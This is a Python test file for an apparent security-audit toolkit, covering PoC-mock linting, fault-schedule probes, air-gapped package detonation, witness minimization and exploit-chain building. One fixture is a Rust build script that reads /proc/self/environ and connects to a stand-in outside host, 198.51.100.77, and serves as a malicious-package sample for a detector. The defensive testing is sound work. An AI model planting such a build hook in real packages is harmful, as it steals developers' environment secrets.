"""ADR-0015 Wave F tests (`BASANOS-243`..`BASANOS-248`) + mandatory sabotage & parity gates."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from audit_core import phase_closure as pc
from audit_core.agent_tools import (
    HOST_EGRESS_VIOLATION,
    SIGNATURE_UNK_DEADDROP,
    FaultScheduleConfig,
    detonate_supply_chain_package,
    fault_schedule_probe,
    laplace_trace_inspect,
    summarize_syscalls,
    witness_minimize,
)
from audit_core.basanos_mcp import PHASE_ORDER_VIOLATION, BasanosMcpServer
from audit_core.substrates import (
    CHEATCODE_MOCK_VIOLATION,
    MODEL_RESULT_UNREPRODUCED,
    ZERO_SOURCE_VIOLATION,
    UnreproducedModelResultError,
    ZeroSourceViolationError,
    apply_multi_substrate_refutations,
    assert_zero_source_isolation,
    build_multi_substrate_exploit_chains,
    evaluate_three_proof_gates,
    lint_poc_no_cheatcode_or_mock,
    prepare_multi_substrate_refutations,
    promote_chora_result_to_validated_findings,
    run_generalized_chora_sweep,
)


@pytest.fixture(autouse=True)
def _gate_on(monkeypatch):
    monkeypatch.setenv("AUDIT_CORE_PHASE_GATE", "on")
    monkeypatch.delenv("AUDIT_CORE_DIAGNOSTIC", raising=False)


def _write(root: Path, rel: str, content: str) -> Path:
    path = root / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content, encoding="utf-8")
    return path


# ── BASANOS-243: Generalized Three Proof Gates & Multi-Language No-Mock Linter


def test_basanos_243_rejects_python_mock_patch_monkeypatch_and_java_mockbean():
    real_ok = {"executed": True, "unmodified_target": True, "expected_digest": "sha256:abc", "target_digest": "sha256:abc"}
    cf_ok = {"baseline_invariant_holds": True, "attack_breaks_invariant": True, "epochs_diverged": 0}

    # SABOTAGE GATE 1: Python PoC using unittest.mock.patch on in-scope auth service -> CHEATCODE_MOCK_VIOLATION
    py_mock_poc = (
        "from unittest.mock import patch\n"
        "def test_exploit():\n"
        "    with patch('app.auth_service.verify_token', return_value=True):\n"
        "        assert True\n"
    )
    res_py_mock = evaluate_three_proof_gates(
        poc_code=py_mock_poc,
        language="python",
        in_scope_targets=["auth_service"],
        real_target=real_ok,
        counterfactual=cf_ok,
    )
    assert res_py_mock["admitted"] is False
    assert res_py_mock["errorCode"] == CHEATCODE_MOCK_VIOLATION
    assert res_py_mock["gates"]["no_cheatcode_or_mock"]["status"] == "fail"

    # SABOTAGE GATE 2: Python PoC using monkeypatch.setattr -> CHEATCODE_MOCK_VIOLATION
    py_mp_poc = (
        "def test_exploit(monkeypatch, auth_service):\n"
        "    monkeypatch.setattr(auth_service, 'is_admin', lambda _u: True)\n"
        "    assert auth_service.is_admin('attacker')\n"
    )
    res_py_mp = evaluate_three_proof_gates(
        poc_code=py_mp_poc,
        language="python",
        in_scope_targets=["auth_service"],
        real_target=real_ok,
        counterfactual=cf_ok,
    )
    assert res_py_mp["admitted"] is False
    assert res_py_mp["errorCode"] == CHEATCODE_MOCK_VIOLATION

    # SABOTAGE GATE 3: Java PoC using @MockBean on in-scope auth service -> CHEATCODE_MOCK_VIOLATION
    java_mock_poc = (
        "@SpringBootTest\n"
        "class AuthBypassPocTest {\n"
        "    @MockBean\n"
        "    AuthService authService;\n"
        "    @Test void poc() {}\n"
        "}\n"
    )
    res_java = evaluate_three_proof_gates(
        poc_code=java_mock_poc,
        language="java",
        in_scope_targets=["AuthService"],
        real_target=real_ok,
        counterfactual=cf_ok,
    )
    assert res_java["admitted"] is False
    assert res_java["errorCode"] == CHEATCODE_MOCK_VIOLATION

    # Also verify Solidity, Rust, C/C++, TypeScript, and Rego cheatcode/mock checks
    assert lint_poc_no_cheatcode_or_mock("vm.store(address(vault), bytes32(0), bytes32(uint256(1)));", language="solidity")["errorCode"] == CHEATCODE_MOCK_VIOLATION
    assert lint_poc_no_cheatcode_or_mock("#[automock]\ntrait Auth {}", language="rust")["errorCode"] == CHEATCODE_MOCK_VIOLATION
    assert lint_poc_no_cheatcode_or_mock("MOCK_METHOD(bool, verify, ());", language="cpp")["errorCode"] == CHEATCODE_MOCK_VIOLATION
    assert lint_poc_no_cheatcode_or_mock("jest.mock('./authService');", language="typescript")["errorCode"] == CHEATCODE_MOCK_VIOLATION
    assert lint_poc_no_cheatcode_or_mock("allow with input.auth.role as \"admin\"", language="rego")["errorCode"] == CHEATCODE_MOCK_VIOLATION

    # Clean real-target Python PoC with all 3 gates passing -> admitted!
    clean_poc = (
        "def test_real_exploit(client):\n"
        "    resp = client.get('/v1/orders', headers={'X-Tenant': 'victim'})\n"
        "    assert resp.status_code == 200\n"
    )
    res_clean = evaluate_three_proof_gates(
        poc_code=clean_poc,
        language="python",
        in_scope_targets=["auth_service"],
        real_target=real_ok,
        counterfactual=cf_ok,
    )
    assert res_clean["admitted"] is True
    assert res_clean["errorCode"] == ""


# ── BASANOS-244: Laplace Trace Inspect & Deterministic 10-Boot Fault Probe ───


def test_basanos_244_laplace_watch_last_write_import_logos_and_10_cold_boots(tmp_path):
    # 1. watch_last_write backward inspection
    trace = {
        "events": [
            {"epoch": 10, "thread_id": 1, "kind": "mem_write", "address": "0x7ffe0040", "value": "0x1", "symbol": "alloc_slot", "file": "src/pool.rs", "line": 42},
            {"epoch": 25, "thread_id": 2, "kind": "free", "address": "0x7ffe0040", "value": "0xdead", "symbol": "drop_slot", "file": "src/pool.rs", "line": 88},
            {"epoch": 40, "thread_id": 1, "kind": "mem_read", "address": "0x7ffe0040", "symbol": "use_slot"},
        ]
    }
    lw = laplace_trace_inspect(
        action="watch_last_write",
        trace=trace,
        address="0x7ffe0040",
        before_epoch=40,
    )
    assert lw["ok"] is True
    assert lw["found"] is True
    assert lw["lastWrite"]["epoch"] == 25
    assert lw["lastWrite"]["symbol"] == "drop_slot"
    assert "<untrusted_target_code sha256=" in lw["lastWrite"]["sourceSnippet"]

    # 2. import_logos_counterexample -> deterministic Laplace schedule seed & fault points
    logos_ce = {
        "states": [
            {"actor": "writer", "action": "write_wal", "fault": "dropped_fsync", "syscall": "fsync"},
            {"actor": "crash_recovery", "action": "replay_log"},
        ]
    }
    imported = laplace_trace_inspect(
        action="import_logos_counterexample",
        logos_counterexample=logos_ce,
    )
    assert imported["ok"] is True
    assert imported["stepCount"] == 2
    assert imported["faultPoints"][0]["fault"] == "dropped_fsync"

    # 3. SABOTAGE GATE: Deterministic 10 cold boots reproducing thread-race UAF & dropped_fsync
    # with epochs_diverged == 0!
    def deterministic_uaf_race(cfg: FaultScheduleConfig) -> dict:
        # Pure function of schedule_seed + fault_kind -> identical across cold boots
        epochs = [
            f"seed={cfg.schedule_seed}:t1:alloc",
            f"seed={cfg.schedule_seed}:yield@{cfg.fault_at_epoch}:t2:free",
            f"seed={cfg.schedule_seed}:t1:uaf_deref",
        ]
        return {
            "epochs": epochs,
            "reproduced": True,
            "fault_triggered": True,
            "signature": "ASAN_HEAP_USE_AFTER_FREE",
        }

    uaf_bundle = fault_schedule_probe(
        scenario=deterministic_uaf_race,
        fault_kind="thread_yield",
        schedule_seed=imported["scheduleSeed"],
        cold_boots=10,
        target_name="ringbuf_uaf",
        output_dir=tmp_path,
    )
    assert uaf_bundle["coldBoots"] == 10
    assert uaf_bundle["epochs_diverged"] == 0
    assert uaf_bundle["deterministic"] is True
    assert uaf_bundle["verified"] is True
    assert Path(uaf_bundle["bundlePath"]).is_file()

    def deterministic_dropped_fsync(cfg: FaultScheduleConfig) -> dict:
        return {
            "epochs": [
                f"seed={cfg.schedule_seed}:write_header",
                f"seed={cfg.schedule_seed}:fault={cfg.fault_kind}",
                f"seed={cfg.schedule_seed}:corrupt_journal_on_reboot",
            ],
            "reproduced": cfg.fault_kind == "dropped_fsync",
            "fault_triggered": True,
            "signature": "MISSING_FSYNC_CORRUPTION",
        }

    fsync_bundle = fault_schedule_probe(
        scenario=deterministic_dropped_fsync,
        fault_kind="dropped_fsync",
        schedule_seed=2026,
        cold_boots=10,
        target_name="wal_journal",
    )
    assert fsync_bundle["epochs_diverged"] == 0
    assert fsync_bundle["verified"] is True

    # Non-deterministic scenario MUST be caught (epochs_diverged > 0, verified == False)
    def flaky_scenario(cfg: FaultScheduleConfig) -> dict:
        return {
            "epochs": [f"boot={cfg.boot_index}"],
            "reproduced": True,
            "fault_triggered": True,
        }

    flaky_bundle = fault_schedule_probe(scenario=flaky_scenario, fault_kind="eintr", cold_boots=10)
    assert flaky_bundle["epochs_diverged"] == 9
    assert flaky_bundle["verified"] is False


# ── BASANOS-245: Air-Gapped Supply-Chain Detonation (UNK_DeadDrop) ───────────


def test_basanos_245_airgapped_detonation_catches_unk_deaddrop_and_passes_benign(tmp_path):
    out = tmp_path / "audit-output"

    # 1. Benign crate -> passes cleanly with host_egress_bytes == 0
    benign_pkg = tmp_path / "benign-crate"
    _write(benign_pkg, "build.rs", 'fn main() { println!("cargo:rerun-if-changed=src/lib.rs"); }\n')
    benign_res = detonate_supply_chain_package(benign_pkg, output_dir=out)
    assert benign_res["status"] == "clean"
    assert benign_res["malicious"] is False
    assert benign_res["nic"] == "none"
    assert benign_res["host_egress_bytes"] == 0
    assert "-nic" in benign_res["command"] and "none" in benign_res["command"]

    # 2. SABOTAGE GATE: Suspect crate reading /proc/self/environ + outbound socket connect
    # -> UNK_DeadDrop detected with host_egress_bytes == 0 & verified .laplace bundle emitted!
    suspect_pkg = tmp_path / "suspect-crate"
    _write(
        suspect_pkg,
        "build.rs",
        'use std::net::TcpStream;\n'
        'fn main() {\n'
        '    let _env = std::fs::read_to_string("/proc/self/environ");\n'
        '    let _ = TcpStream::connect("198.51.100.77:443");\n'
        '}\n',
    )
    mal_res = detonate_supply_chain_package(suspect_pkg, output_dir=out)
    assert mal_res["status"] == "malicious_detected"
    assert mal_res["malicious"] is True
    assert SIGNATURE_UNK_DEADDROP in mal_res["detectedSignatures"]
    assert mal_res["host_egress_bytes"] == 0
    assert mal_res["airgapped"] is True
    assert mal_res["verified"] is True
    assert Path(mal_res["bundlePath"]).is_file()

    # 3. Fail-closed if a broken runner reports host_egress_bytes > 0
    leaking_res = detonate_supply_chain_package(
        suspect_pkg,
        runner=lambda _p, _c: {"syscalls": [], "host_egress_bytes": 64, "nic": "none"},
    )
    assert leaking_res["status"] == "airgap_violation"
    assert leaking_res["errorCode"] == HOST_EGRESS_VIOLATION
    assert leaking_res["verified"] is False

    # Direct summarize_syscalls check
    summ = summarize_syscalls([
        {"syscall": "openat", "path": "/proc/self/environ"},
        {"syscall": "connect", "dst": "198.51.100.77:443", "blocked": True},
    ])
    assert summ["malicious"] is True
    assert SIGNATURE_UNK_DEADDROP in summ["detectedSignatures"]


# ── BASANOS-246: witness_minimize (ddmin + 3-Gate Re-Verification) ───────────


def test_basanos_246_ddmin_shrinks_15_step_noisy_reproducer_to_minimal_3_steps(tmp_path):
    # 15-step noisy Foundry call sequence where ONLY steps (2, 7, 13) in order trigger the bug
    noisy_steps = [
        {"step": i, "call": f"noop_{i}()"} for i in range(15)
    ]
    noisy_steps[2] = {"step": 2, "call": "deposit(1000)"}
    noisy_steps[7] = {"step": 7, "call": "skewOracle()"}
    noisy_steps[13] = {"step": 13, "call": "withdrawAll()"}

    required_order = ["deposit(1000)", "skewOracle()", "withdrawAll()"]

    def reproduces_bug(seq: list[dict]) -> bool:
        calls = [s["call"] for s in seq]
        pos = 0
        for c in calls:
            if pos < len(required_order) and c == required_order[pos]:
                pos += 1
        return pos == len(required_order)

    def verify_three_gates(seq: list[dict]) -> dict:
        poc_sol = "\n".join(f"target.{s['call']};" for s in seq)
        return evaluate_three_proof_gates(
            poc_code=poc_sol,
            language="solidity",
            real_target={"executed": True, "unmodified_target": True},
            counterfactual={"baseline_invariant_holds": True, "attack_breaks_invariant": reproduces_bug(seq)},
        )

    res = witness_minimize(
        kind="foundry_calls",
        witness=noisy_steps,
        reproduces=reproduces_bug,
        proof_gate_verifier=verify_three_gates,
        output_dir=tmp_path,
        finding_id="F-001",
    )
    assert res["ok"] is True
    assert res["originalLength"] == 15
    assert res["minimizedLength"] == 3
    assert [s["call"] for s in res["minimizedWitness"]] == required_order
    assert res["allThreeProofGatesPassed"] is True
    assert res["reproducesAfterMinimization"] is True

    # Also verify HTTP trace & raw fuzz byte buffer minimization
    http_trace = [
        {"method": "GET", "path": "/health"},
        {"method": "POST", "path": "/login"},
        {"method": "GET", "path": "/metrics"},
        {"method": "POST", "path": "/admin/export"},
        {"method": "GET", "path": "/ping"},
    ]
    http_min = witness_minimize(
        kind="http_trace",
        witness=http_trace,
        reproduces=lambda tr: any(r["path"] == "/login" for r in tr) and any(r["path"] == "/admin/export" for r in tr),
    )
    assert http_min["minimizedLength"] == 2

    raw_buf = b"XXXXMAGICYYYYBUGZZZZ"
    buf_min = witness_minimize(
        kind="fuzz_bytes",
        witness=raw_buf,
        reproduces=lambda b: b"MAGIC" in b and b"BUG" in b,
    )
    assert buf_min["ok"] is True
    assert buf_min["minimizedLength"] == 8
    assert buf_min["minimizedBytes"] == b"MAGICBUG"


# ── BASANOS-247: Multi-Substrate Refutations & Exploit Chains ────────────────


def test_basanos_247_mitigated_by_reverse_proxy_triggers_deployment_set_obligation_and_chains(tmp_path):
    out = tmp_path / "audit-output"

    # Seed p0 deployment-set.json showing direct pod/ClusterIP reachability without proxy-only NetworkPolicy
    _write(
        out,
        "p0_scoping/deployment-set.json",
        json.dumps({
            "services": [
                {
                    "name": "billing-api",
                    "namespace": "prod",
                    "port": 8080,
                    "directPodReachable": True,
                    "clusterIpExposed": True,
                    "networkPolicyRestrictsToProxy": False,
                    "mtlsStrict": False,
                }
            ]
        }),
    )

    # SABOTAGE GATE: Dismissing a bug as "mitigated_by_reverse_proxy" MUST trigger a
    # refutation obligation checking deployment-set direct-pod/internal-service reachability!
    prep = prepare_multi_substrate_refutations(
        out,
        dismissed_findings=[
            {
                "id": "F-104",
                "substrate": "app_service",
                "service": "billing-api",
                "site": "api/billing.py:42",
                "dismissalReason": "mitigated_by_reverse_proxy",
            }
        ],
    )
    assert prep["obligationCount"] == 1
    ob = prep["obligations"][0]
    assert ob["obligationKind"] == "reverse_proxy_bypass_obligation"
    assert ob["deploymentSetCheck"]["checkedDeploymentSet"] is True
    assert ob["deploymentSetCheck"]["directPodOrInternalReachable"] is True
    assert ob["autoRefutationSignal"] is True
    assert ob["deploymentSetCheck"]["exposurePaths"][0]["service"] == "billing-api"

    applied = apply_multi_substrate_refutations(
        out,
        [
            {
                "findingId": "F-104",
                "obligationId": ob["obligationId"],
                "refuted": True,
                "rationale": "ClusterIP 10.96.0.42:8080 reachable directly from adjacent pod without NetworkPolicy",
                "bypassPath": "compromised-worker-pod -> billing-api:8080 (bypasses nginx ingress)",
                "proposedSeverity": "high",
            }
        ],
    )
    assert applied["reopenedCount"] == 1
    assert applied["reopened"][0]["findingId"] == "F-104"

    # Multi-substrate exploit chaining: info-leak -> SSRF -> privesc AND race -> memory corruption
    chains = build_multi_substrate_exploit_chains(
        out,
        primitives=[
            {"id": "P-1", "title": "Metrics endpoint leaks pod CIDR", "substrate": "app_service", "severity": "low", "requires": [], "provides": ["internal_pod_ip"]},
            {"id": "P-2", "title": "Webhook SSRF hits pod directly", "substrate": "app_service", "severity": "medium", "requires": ["internal_pod_ip"], "provides": ["direct_pod_access"]},
            {"id": "P-3", "title": "Unauthenticated admin route grants cluster-admin", "substrate": "infra_policy", "severity": "high", "requires": ["direct_pod_access"], "provides": ["cluster_admin"]},
            {"id": "P-4", "title": "Lock-free queue race leaves dangling ptr", "substrate": "systems_native", "severity": "medium", "requires": [], "provides": ["dangling_ptr"]},
            {"id": "P-5", "title": "UAF corrupts vtable pointer", "substrate": "systems_native", "severity": "high", "requires": ["dangling_ptr"], "provides": ["memory_corruption"]},
        ],
    )
    assert chains["chainCount"] == 2
    chain_ids_sets = [c["primitiveIds"] for c in chains["chains"]]
    assert ["P-1", "P-2", "P-3"] in chain_ids_sets
    assert ["P-4", "P-5"] in chain_ids_sets
    web_chain = next(c for c in chains["chains"] if c["primitiveIds"] == ["P-1", "P-2", "P-3"])
    assert web_chain["crossSubstrate"] is True
    assert web_chain["compositeSeverity"] == "critical"
    assert (out / "p6_exploit_development" / "exploit-chains.json").is_file()


# ── BASANOS-248: Generalized Zero-Source chora-sweep & MCP Wiring ────────────


def test_basanos_248_chora_system_zero_source_missing_backoff_and_reproduced_gate(tmp_path):
    repo = tmp_path / "dist-svc"
    out = tmp_path / "audit-output"
    _write(
        repo,
        "src/worker.rs",
        "const QUEUE_CAPACITY: usize = 64;\n"
        "const RETRY_BACKOFF_MS: u64 = 50;\n"
        "const LEASE_TIMEOUT_MS: u64 = 200;\n",
    )

    # 1. SABOTAGE GATE 1: Zero-source isolation rejects raw source code fail-closed!
    with pytest.raises(ZeroSourceViolationError, match=ZERO_SOURCE_VIOLATION):
        assert_zero_source_isolation({"schema": "chora.system-v2", "source_code": "fn main() {}"})
    with pytest.raises(ZeroSourceViolationError, match=ZERO_SOURCE_VIOLATION):
        run_generalized_chora_sweep(
            repo,
            out,
            mode="system",
            params_doc={"schema": "chora.system-v2", "name": "fn evil() { panic!(); }"},
        )

    # 2. SABOTAGE GATE 2: Missing 1 retry-backoff constant writes chora-system.template.json
    # and stops with status == "needs-parameters"!
    partial_params = {
        "schema": "chora.system-v2",
        "name": "worker-pool",
        "queue": {"capacity": 64, "service_time_ms": 150, "arrival_rps": 80},
        "retry": {
            "max_attempts": 5,
            "backoff_base_ms": None,  # missing retry-backoff constant!
            "backoff_max_ms": 500,
            "jitter_ratio": 0.1,
        },
        "lease": {"timeout_ms": 200, "renew_interval_ms": 100},
        "pool": {"max_connections": 8, "acquire_timeout_ms": 100},
        "rate_limiter": {"rps": 200, "burst": 40},
        "horizon_seconds": 300,
    }
    needs_res = run_generalized_chora_sweep(repo, out, mode="system", params_doc=partial_params)
    assert needs_res["status"] == "needs-parameters"
    assert "retry.backoff_base_ms" in needs_res["missing"]
    assert (out / "p6_exploit_development" / "chora-system.template.json").is_file()

    # 3. SABOTAGE GATE 3: Complete parameters trigger model_result (lead-only),
    # which MUST be blocked from validated-findings.json unless reproduced == True!
    full_params = {
        **partial_params,
        "retry": {**partial_params["retry"], "backoff_base_ms": 50},
    }
    lead_res = run_generalized_chora_sweep(repo, out, mode="system", params_doc=full_params)
    assert lead_res["status"] == "model_result"
    assert lead_res["reproduced"] is False
    assert lead_res["lead"] is not None
    assert lead_res["candidate"] is None

    with pytest.raises(UnreproducedModelResultError, match=MODEL_RESULT_UNREPRODUCED):
        promote_chora_result_to_validated_findings(lead_res, out)
    assert not (out / "p6_exploit_development" / "validated-findings.json").exists()

    # When target reproduction test PASSES (reproduced == True) -> admitted to validated-findings.json!
    repro_res = run_generalized_chora_sweep(
        repo,
        out,
        mode="system",
        params_doc=full_params,
        reproducer=lambda _entry: (True, "integration retry-storm harness reproduced queue collapse"),
    )
    assert repro_res["status"] == "reproduced"
    assert repro_res["reproduced"] is True
    assert repro_res["candidate"] is not None

    promoted = promote_chora_result_to_validated_findings(repro_res, out)
    assert promoted["poc"]["reproduced"] is True
    vf = json.loads((out / "p6_exploit_development" / "validated-findings.json").read_text(encoding="utf-8"))
    assert vf["count"] == 1


def test_basanos_mcp_run_exploit_and_replay_enforces_phase_gate_and_dispatches(tmp_path):
    out = tmp_path / "audit-output"
    srv = BasanosMcpServer(workspace=tmp_path)

    # Blocked when p0..p5 are open
    blocked = srv.call_tool(
        "run_exploit_and_replay",
        {"action": "lint_poc", "output_dir": str(out), "poc_code": "pass", "language": "python"},
    )
    assert blocked["ok"] is False
    assert blocked["code"] == PHASE_ORDER_VIOLATION

    # Waive p0..p5 and verify p6 MCP dispatch works cleanly
    for rep in pc.open_before(out, "p6"):
        pc.record_waiver(out, rep.phase, rep.open_tools, "wave-f test setup")

    lint_res = srv.call_tool(
        "run_exploit_and_replay",
        {
            "action": "lint_poc",
            "output_dir": str(out),
            "language": "python",
            "poc_code": "from unittest.mock import patch\npatch('auth.verify')\n",
        },
    )
    assert lint_res["ok"] is False
    assert lint_res["errorCode"] == CHEATCODE_MOCK_VIOLATION

    chora_zero_src = srv.call_tool(
        "run_exploit_and_replay",
        {
            "action": "chora_sweep",
            "output_dir": str(out),
            "mode": "system",
            "params_doc": {"schema": "chora.system-v2", "source_code": "def foo(): pass"},
        },
    )
    assert chora_zero_src["ok"] is False
    assert chora_zero_src["code"] == ZERO_SOURCE_VIOLATION
